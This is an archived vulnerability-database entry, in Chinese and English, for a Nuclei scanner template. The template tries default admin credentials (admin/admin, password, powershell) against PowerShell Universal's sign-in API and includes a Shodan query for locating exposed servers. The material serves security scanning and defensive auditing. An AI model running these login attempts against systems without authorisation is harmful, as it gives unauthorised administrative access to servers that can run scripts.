---
title: 'powershell-default-login: PowerShell Universal - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PowerShell Universal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/powershell/powershell-default-login.yaml
biupoc_url: https://poc.biu.life/ti/GtEBQTybhzMJNvvnXgDI7bVZ8uWAqWGVZGYnNDivixeAoZAd_mHKCt3diTKS7YyVAVhDkTWxOAv_GY0AyhfmgzQuozON9MrNx2I
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/powershell/powershell-default-login.yaml
- https://docs.powershelluniversal.com/security/local-accounts
- https://support.ironmansoftware.com/portal/en/kb/articles/kb0028-update-the-default-admin-password-during-startup
- https://docs.powershelluniversal.com/config/hosting
- https://forums.ironmansoftware.com/t/login-after-installation-does-not-work-admin-admin/10290
- https://github.com/projectdiscovery/nuclei-templates/issues/8954
- https://docs.powershelluniversal.com/security/security
- https://s4e.io/tools/powershell-universal-default-credentials-scanner
- https://docs.powershelluniversal.com/v3/config/security
---

# powershell-default-login: PowerShell Universal - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GtEBQTybhzMJNvvnXgDI7bVZ8uWAqWGVZGYnNDivixeAoZAd_mHKCt3diTKS7YyVAVhDkTWxOAv_GY0AyhfmgzQuozON9MrNx2I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PowerShell Universal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PowerShell Universal default admin credentials were discovered.

## PoC

```yaml
id: powershell-default-login

info:
  name: PowerShell Universal - Default Login
  author: ap3r
  severity: high
  description: |
    PowerShell Universal default admin credentials were discovered.
  reference:
    - https://ironmansoftware.com/powershell-universal
  metadata:
    verified: true
    max-request: 3
    shodan-query: "html:\"PowerShell Universal\""
  tags: default-login,powershell-universal,vuln

http:
  - raw:
      - |
        POST /api/v1/signin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: clusterbomb
    payloads:
      username:
        - admin
      password:
        - admin
        - password
        - powershell

    host-redirects: true
    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - 'Set-Cookie'

      - type: word
        part: body
        words:
          - '{"returnUrl":"/admin"}'

      - type: word
        part: body
        words:
          - '{"errorMessage":"Bad username or password"}'
        negative: true
# digest: 4b0a004830460221009c9d9249fba75f47b1da5350b8097e0841ab104a8679c036ec7e60f52a43f083022100e4ac5630db674e25ccf0a3735c9e765ff7c18ca05fecdf453d8fc04014877476:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_powershell-default-login-powershell-universal-default-login.yaml`](../../pocs/2025/2025_powershell-default-login-powershell-universal-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/powershell/powershell-default-login.yaml
- https://docs.powershelluniversal.com/security/local-accounts
- https://support.ironmansoftware.com/portal/en/kb/articles/kb0028-update-the-default-admin-password-during-startup
- https://docs.powershelluniversal.com/config/hosting
- https://forums.ironmansoftware.com/t/login-after-installation-does-not-work-admin-admin/10290
- https://github.com/projectdiscovery/nuclei-templates/issues/8954
- https://docs.powershelluniversal.com/security/security
- https://s4e.io/tools/powershell-universal-default-credentials-scanner
- https://docs.powershelluniversal.com/v3/config/security
